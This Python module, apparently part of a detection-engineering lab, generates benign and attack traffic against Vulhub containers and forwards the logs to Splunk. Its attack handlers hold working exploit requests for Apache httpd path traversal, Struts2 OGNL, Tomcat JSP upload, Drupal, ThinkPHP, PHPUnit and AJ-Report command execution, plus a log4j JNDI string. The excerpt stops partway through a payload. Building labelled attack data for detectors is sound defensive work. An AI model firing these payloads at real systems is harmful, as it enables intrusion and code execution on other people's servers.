"""Capture bounded Vulhub traffic and ship canonical, label-free Splunk events."""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import math
import os
import pickle
import random
import re
import shlex
import socket
import struct
import sys
import tempfile
import threading
import time
import uuid
import zlib
from collections import deque
from collections.abc import Iterable
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import httpx
import yaml

from portal.modules.security.core.siem.network_capture import _tcp_streams
from scripts import lab_host, lab_targets
from scripts.hunt_bed import service_log_profiles
from scripts.hunt_bed.ingest_native import parse_time
from scripts.hunt_bed.service_log_profiles import (
    ComposeRestart,
    Exec,
    Http,
    ServiceLogProfile,
    Stream,
)

KEYS_DIR = Path("/Volumes/data01/hunt_keys")
ATTACKER_IP = "198.51.100.77"
BENIGN_IPS = tuple(f"192.0.2.{number}" for number in range(10, 31))
CANONICAL_SOURCETYPES = {
    "access_combined",
    "syslog",
    "container:stdout",
    "redis:log",
    "solr:log",
    "nginx:error",
    "tomcat:catalina",
} | service_log_profiles.sourcetypes()
_INDEX_RE = re.compile(r"^hb_lab_[A-Za-z0-9_-]{1,100}$")
_RAW_PATH_RE = re.compile(r"^[A-Za-z0-9._/-]+$")
# Salt master req channel (ZeroMQ); HTTP-preferred port picking lands on the salt-api port.
_PREFERRED_CONTAINER_PORTS = {"saltstack": 4506}
_COMBINED_RE = re.compile(r'^\S+ \S+ \S+ \[[^]]+\] "[A-Z]+ \S+ HTTP/\d(?:\.\d)?"')
_DOCKER_TS_RE = re.compile(r"^(\d{4}-\d{2}-\d{2}T\S+) (.*)$")
_NGINX_ERROR_RE = re.compile(
    r"\d{4}/\d{2}/\d{2} \d{2}:\d{2}:\d{2} \[(?:error|warn|notice|crit|alert|emerg)\]"
)
_TOMCAT_CATALINA_RE = re.compile(r"(?:org\.apache\.catalina|org\.apache\.coyote|INFO \[|SEVERE \[)")
_RAW_CVES = {
    "httpd/cve-2021-41773": "CVE-2021-41773",
    "struts2/s2-045": "CVE-2017-5638",
    "spring/cve-2022-22965": "CVE-2022-22965",
    "postgres/cve-2019-9193": "CVE-2019-9193",
    "elasticsearch/cve-2015-1427": "CVE-2015-1427",
}
_BENIGN_PATHS = (
    "/",
    "/favicon.ico",
    "/robots.txt",
    "/health",
    "/login",
    "/index.html",
    "/assets/app.css",
)
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "curl/8.5.0",
)


def _target_details(target_id: str) -> tuple[dict[str, Any] | None, str, str]:
    target = lab_targets._find_target(target_id)
    if target:
        if target.get("source") != "vulhub" or not target.get("path"):
            raise ValueError(f"target is not a Vulhub environment: {target_id}")
        path = str(target["path"])
    else:
        path = target_id.removeprefix("vulhub/")
        if (
            not _RAW_PATH_RE.fullmatch(path)
            or path.startswith("/")
            or any(part in ("", ".", "..") for part in path.split("/"))
        ):
            raise ValueError("raw Vulhub paths must be relative path components")
    return target, path, _target_kind(target_id, path)


def _target_kind(target_id: str, path: str) -> str:
    identity = f"{target_id}/{path}".lower()
    for marker, kind in (("redis", "redis"), ("solr", "solr"), ("log4j", "solr")):
        if marker in identity:
            return kind
    for marker, kind in (
        ("postgres", "postgres"),
        ("elasticsearch", "elasticsearch"),
        ("struts2", "struts2"),
        ("spring", "spring"),
        ("httpd", "httpd"),
        ("dns", "dns"),
        ("java", "java_rmi"),
        ("libssh", "libssh"),
        ("mysql", "mysql"),
        ("mongo-express", "mongo"),
        ("openssh", "openssh"),
        ("rsync", "rsync"),
        ("samba", "samba"),
        ("rocketmq", "rocketmq"),
        ("saltstack", "saltstack"),
        ("erlang", "erlang"),
        ("polkit", "polkit"),
        ("openssl", "openssl"),
        ("inetutils", "inetutils"),
        ("opensmtpd", "opensmtpd"),
        ("python", "python"),
        ("git", "git"),
        ("imagemagick", "imagemagick"),
        ("jmeter", "jmeter"),
        ("joomla", "joomla"),
        ("kibana", "kibana"),
        ("metersphere", "metersphere"),
        ("ofbiz", "ofbiz"),
        ("php", "php_fpm"),
        ("budibase", "budibase"),
        ("craftcms", "craftcms"),
        ("dataease", "dataease"),
        ("django", "django"),
        ("drupal", "drupal"),
        ("ingress-nginx", "ingress_nginx"),
        ("tikiwiki", "tikiwiki"),
        ("yapi", "yapi"),
    ):
        if marker in identity:
            return kind
    for marker in ("tomcat", "nginx"):
        if marker in identity:
            return marker
    return "generic"


# -- protocol helpers for non-HTTP services ----------------------------------


def _dns_query(host: str, port: int, qname: str = "example.com", qtype: str = "A") -> int:
    """Send a benign DNS A-query over UDP. Returns 1 on success."""
    query = _build_dns_query(qname, qtype)
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(query)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _build_dns_query(qname: str, qtype: str = "A") -> bytes:
    """Build a minimal DNS query packet."""
    import struct

    # Transaction ID + flags + counts
    header = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    # Question section
    qname_bytes = b""
    for label in qname.split("."):
        qname_bytes += bytes([len(label)]) + label.encode("ascii")
    qname_bytes += b"\x00"
    qtype_val = 1 if qtype.upper() == "A" else 28  # A=1, AAAA=28
    question = qname_bytes + struct.pack("!HH", qtype_val, 1)  # type, class=IN
    return header + question


def _dns_axfr(host: str, port: int) -> int:
    """DNS zone transfer (AXFR) attack probe. TCP required."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # TCP DNS: length-prefixed query with AXFR (type=252)
            query = _build_dns_query("example.com", "AXFR")
            length = struct.pack("!H", len(query))
            conn.sendall(length + query)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rmi_lookup(host: str, port: int, client_name: str = "portal-benign") -> int:
    """Benign RMI registry lookup (JRMP)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # JRMP: magic + type(LOOKUP=3) + stream version
            conn.sendall(b"\xac\xed\x00\x05\x00\x03" + client_name.encode() + b"\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rmi_deserialize(host: str, port: int) -> int:
    """RMI deserialization attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # JRMP INVOKEDISTANT (type=2) with a minimal serialized object header
            conn.sendall(b"\xac\xed\x00\x05\x00\x02" + b"\x70\x76\x72\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _ssh_handshake(host: str, port: int) -> int:
    """Benign SSH protocol version exchange."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"SSH-2.0-PythonProbe\r\n")
            conn.recv(1024)
        return 1
    except OSError:
        return 0


def _ssh_auth_probe(host: str, port: int) -> int:
    """SSH auth probe (version exchange + disconnect)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"SSH-2.0-Attacker\r\n")
            conn.recv(1024)
            # Send SSH_MSG_DISCONNECT
            conn.sendall(b"\x03\x00\x00\x00\x0fSSH-2.0-Attacker\x03\x00\x00\x00\x00")
        return 1
    except OSError:
        return 0


def _mysql_handshake(host: str, port: int, user: str = "portal-benign") -> int:
    """Benign MySQL protocol handshake."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Minimal MySQL handshake request
            body = (
                b"\x07\x00\x01\x03"
                + b"\x08\x00\x00\x00"
                + user.encode()
                + b"\x00\x6d\x79\x73\x71\x6c\x5f\x6e\x61\x74\x69\x76\x65\x5f\x70\x61\x73\x73\x77\x6f\x72\x64\x00\x00"
            )
            packet = struct.pack("!I", len(body)) + b"\x00" + body
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _mysql_auth_bypass(host: str, port: int) -> int:
    """MySQL authentication bypass probe (empty password)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Request with empty password
            body = b"\x07\x00\x01\x03" + b"\x08\x00\x00\x00" + b"root\x00" + b"\x00\x00"
            packet = struct.pack("!I", len(body)) + b"\x00" + body
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smtp_ehlo(host: str, port: int) -> int:
    """Benign SMTP EHLO."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"EHLO lab\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smtp_mail_probe(host: str, port: int) -> int:
    """SMTP mail probe (MAIL FROM)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"EHLO lab\r\nMAIL FROM:<attacker@lab>\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rsync_module_list(host: str, port: int) -> int:
    """Benign rsync module listing."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"\x00\x28\x00\x00\x00\x00\x00\x00module-list\x00\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rsync_transfer(host: str, port: int) -> int:
    """Rsync file transfer probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"\x00\x28\x00\x00\x00\x00\x00\x00file-list\x00\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


_ZMTP_GREETING = b"\xff" + b"\x00" * 8 + b"\x7f" + b"\x03\x01" + b"\x00" * 52


def _salt_master_greeting(host: str, port: int) -> int:
    """ZMTP 3.0 greeting exchange with a salt master port (ZeroMQ)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(_ZMTP_GREETING)
            reply = conn.recv(64)
        if len(reply) >= 10 and reply[0] == 0xFF and reply[9] == 0x7F:
            return 1
    except OSError:
        return 0
    return 0


def _attack_saltstack(host: str, port: int) -> tuple[int, dict[str, object]]:
    greeting = _salt_master_greeting(host, port)
    if not greeting:
        return 0, {
            "protocol": "ZeroMQ 3.0 greeting handshake",
            "error": "no ZMTP greeting from the salt master port",
            "target": f"{host}:{port}",
        }
    return 1, {
        "protocol": "ZeroMQ 3.0 greeting handshake",
        "target": f"{host}:{port}",
        "note": "salt master req payload not replayed: salt payload framing not implemented",
    }


def _smb_negotiate(host: str, port: int) -> int:
    """SMB negotiation probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # SMB NEGOTIATE REQUEST (minimal)
            smb = b"\xffSMB" + b"\x72\x00\x00\x00" + b"\x00" * 23
            conn.sendall(smb)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smb_enum(host: str, port: int) -> int:
    """SMB enumeration attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            smb = b"\xffSMB" + b"\x83\x00\x00\x00" + b"\x00" * 23
            conn.sendall(smb)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rocketmq_heartbeat(host: str, port: int) -> int:
    """Benign RocketMQ heartbeat probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # RocketMQ heartbeat request (HEARTBEAT = 502)
            body = b"portal-benign"
            header = struct.pack("!I", len(body) + 4) + struct.pack("!H", 502)
            conn.sendall(header + body)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rocketmq_broker_probe(host: str, port: int) -> int:
    """RocketMQ broker probe (broker heartbeat with elevated privileges)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            body = b"attacker"
            header = struct.pack("!I", len(body) + 4) + struct.pack("!H", 502)
            conn.sendall(header + body)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _erlang_greeting(host: str, port: int) -> int:
    """Benign Erlang distribution protocol greeting."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Erlang distribution NIF greeting
            cookie = b"erlang-cookie"
            name = b"benign@lab"
            packet = (
                b"\x00"
                + struct.pack("!B", len(name))
                + name
                + b"\x00"
                + struct.pack("!B", len(cookie))
                + cookie
            )
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _erlang_nodetool_probe(host: str, port: int) -> int:
    """Erlang nodetool attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            cookie = b"erlang-cookie"
            name = b"attacker@lab"
            packet = (
                b"\x00"
                + struct.pack("!B", len(name))
                + name
                + b"\x00"
                + struct.pack("!B", len(cookie))
                + cookie
            )
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _telnet_connect(host: str, port: int) -> int:
    """Benign telnet connection (inetutils)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _telnet_login(host: str, port: int) -> int:
    """Telnet login probe (inetutils)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"root\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def canonical_sourcetype(target_id: str, raw_line: str) -> str:
    """Map a raw service log line to its canonical Splunk TA sourcetype."""
    _target, path, kind = _target_details(target_id)
    if kind == "redis":
        return "redis:log"
    if kind == "solr":
        return "solr:log"
    if kind in {"nginx", "tomcat", "httpd", "struts2", "spring"}:
        if _COMBINED_RE.match(raw_line):
            return "access_combined"
        if kind == "nginx" and _NGINX_ERROR_RE.match(raw_line):
            return "nginx:error"
        if kind == "tomcat" and _TOMCAT_CATALINA_RE.match(raw_line):
            return "tomcat:catalina"
    return "container:stdout"


def _restart_plan(restart: ComposeRestart) -> dict[str, Any]:
    plan: dict[str, Any] = {"mechanism": "compose override applied before the capture window"}
    if restart.command:
        plan["command"] = list(restart.command)
    if restart.flags:
        plan["flags"] = list(restart.flags)
    if restart.environment:
        plan["environment"] = dict(restart.environment)
    if restart.volumes:
        plan["volumes"] = list(restart.volumes)
    return plan


def _dry_run_plan(target_id: str, index: str, benign_requests: int) -> dict[str, Any]:
    target, path, kind = _target_details(target_id)
    host = str((target or {}).get("host", lab_targets.LAB_VULHUB_HOST))
    port = (target or {}).get("port")
    sourcetypes = (
        ["access_combined", "nginx:error"]
        if kind == "nginx"
        else (
            ["access_combined", "tomcat:catalina"]
            if kind == "tomcat"
            else ["access_combined", "syslog"]
            if kind == "httpd"
            else [{"redis": "redis:log", "solr": "solr:log"}.get(kind, "container:stdout")]
        )
    )
    plan = {
        "status": "dry_run",
        "target_id": target_id,
        "target_host": host,
        "port": port,
        "index": index,
        "benign_requests": benign_requests,
        "attack_requests": 3 if kind == "tomcat" else 1,
        "sourcetypes": sourcetypes,
        "key_path": str(KEYS_DIR / f"{index}_key.json"),
    }
    profile = service_log_profiles.PROFILES.get(kind)
    if profile:
        profile_section = {
            "profile": profile.kind,
            "images": list(profile.images),
            "sourcetypes": sorted(
                {stream.sourcetype for stream in profile.streams}
                | ({profile.log_sourcetype} if profile.log_sourcetype else set())
            ),
            "probes": {
                "benign": _probe_name(_benign_handler(kind), "http_get"),
                "attack": _probe_name(_attack_handler(kind, path), "web_attack_probe"),
            },
        }
        if profile.env_keys:
            profile_section["env_keys"] = list(profile.env_keys)
        if profile.restart:
            profile_section["restart"] = _restart_plan(profile.restart)
        plan["service_log_profile"] = profile_section
    else:
        gap = service_log_profiles.PROFILE_GAPS.get(kind)
        if gap:
            plan["service_log_gap"] = gap
    plan["flow_capture"] = {
        "sourcetype": service_log_profiles.FLOW_SOURCETYPE,
        "tool": "tcpdump",
        "interface": "any",
        "host": "lab LXC 112",
        "derived": ["bro:json (zeek)", "portal:pcap_http (pcap fallback)"],
    }
    return plan


def _validate_request(index: str, benign_requests: int) -> None:
    if not _INDEX_RE.fullmatch(index):
        raise ValueError("index must start with hb_lab_ and contain only letters, digits, _ or -")
    if benign_requests < 0:
        raise ValueError("benign request count must be non-negative")


def _http_exchange(
    method: str, url: str, headers: dict[str, str], content: str | bytes | None = None
) -> tuple[int, dict[str, str], str]:
    response = httpx.request(
        method,
        url,
        headers=headers,
        content=content,
        timeout=8.0,
        follow_redirects=False,
        verify=False,
    )
    response_headers = {name.lower(): value for name, value in response.headers.items()}
    return int(response.status_code), response_headers, response.text[:4096]


def _http_request(
    method: str, url: str, headers: dict[str, str], content: str | None = None
) -> int:
    status, _headers, _body = _http_exchange(method, url, headers, content)
    return status


def _redis_command(host: str, port: int, *parts: str, client_name: str | None = None) -> None:
    with socket.create_connection((host, port), timeout=5.0) as connection:
        connection.settimeout(5.0)
        if client_name:
            connection.sendall(_resp("CLIENT", "SETNAME", client_name))
            if not connection.recv(1024):
                raise RuntimeError("Redis closed the client-name setup connection")
        connection.sendall(_resp(*parts))
        if not connection.recv(4096):
            raise RuntimeError("Redis returned no response to a read-only request")


def _resp(*parts: str) -> bytes:
    encoded = [part.encode("utf-8") for part in parts]
    return b"*%d\r\n" % len(encoded) + b"".join(
        b"$%d\r\n" % len(part) + part + b"\r\n" for part in encoded
    )


def _send_benign_traffic(
    kind: str, host: str, port: int, target_id: str, index: str, count: int
) -> int:
    rng = random.Random(f"{target_id}:{index}")
    for number in range(count):
        try:
            _benign_dispatch(kind, host, port, number)
        except OSError:
            continue
        if number + 1 < count:
            time.sleep(rng.uniform(0.04, 0.16))
    return count


# Lazy dispatch tables — populated after all handler functions are defined.
_BENIGN_DISPATCH: dict[str, tuple[str, ...]] = {}
_BENIGN_HANDLERS: dict[str, Any] = {}


def _benign_dispatch(kind: str, host: str, port: int, number: int) -> None:
    """Route a benign probe to the correct protocol handler."""
    handler = _benign_handler(kind)
    if handler:
        if kind == "redis":
            command = _BENIGN_DISPATCH.get("redis", ("PING",))[number % 4]
            handler(host, port, *command.split())
        elif kind == "dns":
            handler(host, port, "example.com", ("A", "AAAA", "MX", "TXT")[number % 4])
        elif kind == "java_rmi":
            handler(host, port, f"benign-{number}")
        elif kind == "mysql":
            handler(host, port, f"benign_{number}")
        else:
            handler(host, port)
    else:
        _http_request("GET", f"http://{host}:{port}/", _benign_headers())


def _benign_headers() -> dict[str, str]:
    return {
        "User-Agent": "Mozilla/5.0 Chrome/128.0",
        "X-Forwarded-For": BENIGN_IPS[0],
        "Accept": "text/html",
    }


def _postgres_startup(host: str, port: int, application_name: str) -> None:
    parameters = (
        b"user\x00portal_probe\x00database\x00postgres\x00application_name\x00"
        + application_name.encode("utf-8")
        + b"\x00\x00"
    )
    body = struct.pack("!I", 196608) + parameters
    message = struct.pack("!I", len(body) + 4) + body
    with socket.create_connection((host, port), timeout=5.0) as connection:
        connection.sendall(message)


def _send_web_attack_probe(kind: str, host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    base_url = f"http://{host}:{port}"
    if kind == "httpd":
        path = "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
        status, _response_headers, body = _http_exchange("GET", f"{base_url}{path}", headers)
        return 1, {
            "headers": headers,
            "method": "GET",
            "path": path,
            "http_status": status,
            "exploit": True,
            "effect": "passwd_disclosure",
            "effect_verified": "root:" in body,
            "response_excerpt": body[:1024],
        }
    if kind == "struts2":
        headers["Content-Type"] = (
            "%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']"
            ".addHeader('vulhub',233*233)}.multipart/form-data"
        )
        status, response_headers, _body = _http_exchange("POST", f"{base_url}/", headers, "")
        evaluated = response_headers.get("vulhub")
        return 1, {
            "headers": headers,
            "method": "POST",
            "path": "/",
            "body": "",
            "http_status": status,
            "exploit": True,
            "effect": "ognl_content_type_evaluation",
            "effect_verified": evaluated == "54289",
            "response_header_vulhub": evaluated,
        }
    if kind == "spring":
        path = "/"
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        body = "class.module.classLoader.resources.context.parent.pipeline.first.pattern=probe"
        status = _http_request("POST", f"{base_url}{path}", headers, body)
        return 1, {
            "headers": headers,
            "method": "POST",
            "path": path,
            "body": body,
            "http_status": status,
            "exploit": True,
            "effect": "access_log_pattern_write",
            "effect_verified": False,
        }
    if kind == "elasticsearch":
        path = "/_search"
        headers["Content-Type"] = "application/json"
        body = '{"script_fields":{"probe":{"script":"1+1"}}}'
        status = _http_request("POST", f"{base_url}{path}", headers, body)
        return 1, {
            "headers": headers,
            "method": "POST",
            "path": path,
            "body": body,
            "http_status": status,
            "exploit": True,
            "effect": "dynamic_script_evaluation",
            "effect_verified": False,
        }
    raise ValueError(f"no web probe recipe for {kind}")


def _send_attack_probe(kind: str, path: str, host: str, port: int) -> tuple[int, dict[str, object]]:
    handler = _attack_handler(kind, path)
    return handler(host, port)  # type: ignore[no-any-return]


# Lazy dispatch tables — populated after all handler functions are defined.
_ATTACK_HANDLERS: dict[str, Any] = {}
_BENIGN_FALLBACKS: dict[str, Any] = {}
_ATTACK_FALLBACKS: dict[str, Any] = {}
# Env-specific exploit probes (Vulhub README PoCs), keyed by lowercase vulhub path.
_ATTACK_PROBES_BY_PATH: dict[str, Any] = {}


def _benign_handler(kind: str) -> Any:
    """Protocol handler for a benign probe; None means the plain HTTP GET."""
    return _BENIGN_HANDLERS.get(kind) or _BENIGN_FALLBACKS.get(kind)


def _attack_handler(kind: str, path: str = "") -> Any:
    probe = _ATTACK_PROBES_BY_PATH.get(path.lower())
    if probe:
        return probe
    return _ATTACK_HANDLERS.get(kind) or _ATTACK_FALLBACKS.get(kind) or _attack_http_generic


def _probe_name(handler: Any, fallback: str) -> str:
    """Handler name for the dry-run plan; lambdas and the HTTP GET show the fallback."""
    name = getattr(handler, "__name__", "")
    return name.removeprefix("_") if name and name != "<lambda>" else fallback


def _attack_redis(host: str, port: int) -> tuple[int, dict[str, object]]:
    _redis_command(
        host,
        port,
        "EVAL",
        "return redis.call('PING')",
        "0",
        client_name=ATTACKER_IP,
    )
    return 1, {
        "client_name": ATTACKER_IP,
        "protocol": "RESP",
        "command": ["EVAL", "return redis.call('PING')", "0"],
    }


def _attack_nginx(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    headers["Range"] = "bytes=0-0,1-1"
    status = _http_request("GET", f"http://{host}:{port}/", headers)
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": "/",
        "http_status": status,
        "exploit": True,
    }


def _attack_solr(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"User-Agent": "${jndi:ldap://127.0.0.1:1/a}"}
    status = _http_request("GET", f"http://{host}:{port}/solr/", headers)
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": "/solr/",
        "http_status": status,
        "exploit": True,
    }


def _attack_postgres(host: str, port: int) -> tuple[int, dict[str, object]]:
    _postgres_startup(host, port, ATTACKER_IP)
    return 1, {"protocol": "PostgreSQL startup", "application_name": ATTACKER_IP}


def _attack_tomcat(host: str, port: int) -> tuple[int, dict[str, object]]:
    put_path = "/probe.jsp/"
    jsp_url = f"http://{host}:{port}/probe.jsp"
    payload = '<%@ page contentType="text/plain" %><%= 7*6 %>ok'
    attack_headers = {"X-Forwarded-For": ATTACKER_IP}
    count = 0
    probe_failed = False
    statuses: list[int] = []
    executed_body = ""
    try:
        count += 1
        statuses.append(
            _http_request("PUT", f"http://{host}:{port}{put_path}", attack_headers, payload)
        )
        count += 1
        get_status, _response_headers, executed_body = _http_exchange(
            "GET", jsp_url, attack_headers
        )
        statuses.append(get_status)
    except BaseException:
        probe_failed = True
        raise
    finally:
        try:
            count += 1
            status = _http_request("DELETE", f"http://{host}:{port}{put_path}", attack_headers)
            statuses.append(status)
            if status not in {200, 202, 204, 404}:
                raise RuntimeError(f"Tomcat probe cleanup failed with HTTP {status}")
        except Exception:
            if not probe_failed:
                raise
    return count, {
        "method_sequence": ["PUT", "GET", "DELETE"],
        "path": put_path,
        "body": payload,
        "http_status": statuses[1] if len(statuses) > 1 else None,
        "http_statuses": statuses,
        "exploit": True,
        "effect": "uploaded_jsp_execution",
        "effect_verified": "42ok" in executed_body,
        "response_excerpt": executed_body[:1024],
    }


def _attack_dns(host: str, port: int) -> tuple[int, dict[str, object]]:
    _dns_axfr(host, port)
    return 1, {"protocol": "DNS AXFR", "target": f"{host}:{port}"}


def _attack_java_rmi(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rmi_deserialize(host, port)
    return 1, {"protocol": "RMI deserialization", "target": f"{host}:{port}"}


def _attack_ssh(host: str, port: int) -> tuple[int, dict[str, object]]:
    _ssh_auth_probe(host, port)
    return 1, {"protocol": "SSH auth probe", "target": f"{host}:{port}"}


def _attack_mysql(host: str, port: int) -> tuple[int, dict[str, object]]:
    _mysql_auth_bypass(host, port)
    return 1, {"protocol": "MySQL auth bypass", "target": f"{host}:{port}"}


def _attack_smtp(host: str, port: int) -> tuple[int, dict[str, object]]:
    _smtp_mail_probe(host, port)
    return 1, {"protocol": "SMTP MAIL probe", "target": f"{host}:{port}"}


def _attack_rsync(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rsync_transfer(host, port)
    return 1, {"protocol": "rsync file transfer", "target": f"{host}:{port}"}


def _attack_samba(host: str, port: int) -> tuple[int, dict[str, object]]:
    _smb_enum(host, port)
    return 1, {"protocol": "SMB enumeration", "target": f"{host}:{port}"}


def _attack_rocketmq(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rocketmq_broker_probe(host, port)
    return 1, {"protocol": "RocketMQ broker probe", "target": f"{host}:{port}"}


def _attack_erlang(host: str, port: int) -> tuple[int, dict[str, object]]:
    _erlang_nodetool_probe(host, port)
    return 1, {"protocol": "Erlang nodetool", "target": f"{host}:{port}"}


def _attack_telnet(host: str, port: int) -> tuple[int, dict[str, object]]:
    _telnet_login(host, port)
    return 1, {"protocol": "telnet login", "target": f"{host}:{port}"}


def _attack_thinkphp_5_rce(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = (
        "/index.php?s=/Index/\\think\\app/invokefunction"
        "&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1"
    )
    status, _response_headers, body = _http_exchange("GET", f"http://{host}:{port}{path}", headers)
    return 1, {
        "headers": headers,
        "method": "GET",
        "path": path,
        "http_status": status,
        "exploit": True,
        "effect": "phpinfo_execution",
        "effect_verified": "phpinfo()" in body,
        "response_excerpt": body[:1024],
    }


def _attack_drupal_cve_2018_7600(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {
        "X-Forwarded-For": ATTACKER_IP,
        "Content-Type": "application/x-www-form-urlencoded",
    }
    path = "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
    body = (
        "form_id=user_register_form&_drupal_ajax=1"
        "&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id"
    )
    status, _response_headers, response = _http_exchange(
        "POST", f"http://{host}:{port}{path}", headers, body
    )
    return 1, {
        "headers": headers,
        "method": "POST",
        "path": path,
        "body": body,
        "http_status": status,
        "exploit": True,
        "effect": "command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_phpunit_cve_2017_9841(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    path = "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"
    body = "<?php echo 'portal5-'.(7*7);"
    status, _response_headers, response = _http_exchange(
        "POST", f"http://{host}:{port}{path}", headers, body
    )
    return 1, {
        "headers": headers,
        "method": "POST",
        "path": path,
        "body": body,
        "http_status": status,
        "exploit": True,
        "effect": "php_code_evaluation",
        "effect_verified": "portal5-49" in response,
        "response_excerpt": response[:1024],
    }


def _attack_aj_report_cnvd_2024_15077(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json;charset=UTF-8"}
    path = "/dataSetParam/verification;swagger-ui/"
    rule = (
        "function verification(data){"
        'a = new java.lang.ProcessBuilder("id").start().getInputStream();'
        "r=new java.io.BufferedReader(new java.io.InputStreamReader(a));"
        "ss='';while((line = r.readLine()) != null){ss+=line};return ss;}"
    )
    body = json.dumps(
        {
            "ParamName": "",
            "paramDesc": "",
            "paramType": "",
            "sampleItem": "1",
            "mandatory": True,
            "requiredFlag": 1,
            "validationRules": rule,
        }
    )
    status, _response_headers, response = _http_exchange(
        "POST", f"http://{host}:{port}{path}", headers, body
    )
    return 1, {
        "headers": headers,
        "method": "POST",
        "path": path,
        "body": body,
        "http_status": status,
        "exploit": True,
        "effect": "java_command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_apache_cxf_cve_2024_28752(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {
        "X-Forwarded-For": ATTACKER_IP,
        "Content-Type": "multipart/related; boundary=----kkkkkk123123213",
    }
    path = "/test"
    body = (
        "------kkkkkk123123213\r\n"
        'Content-Disposition: form-data; name="1"\r\n'
        "\r\n"
        '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" '
        'xmlns:web="http://service.namespace/">\r\n'
        "   <soapenv:Header/>\r\n"
        "   <soapenv:Body>\r\n"
        "      <web:test>\r\n"
        "         <arg0>\r\n"
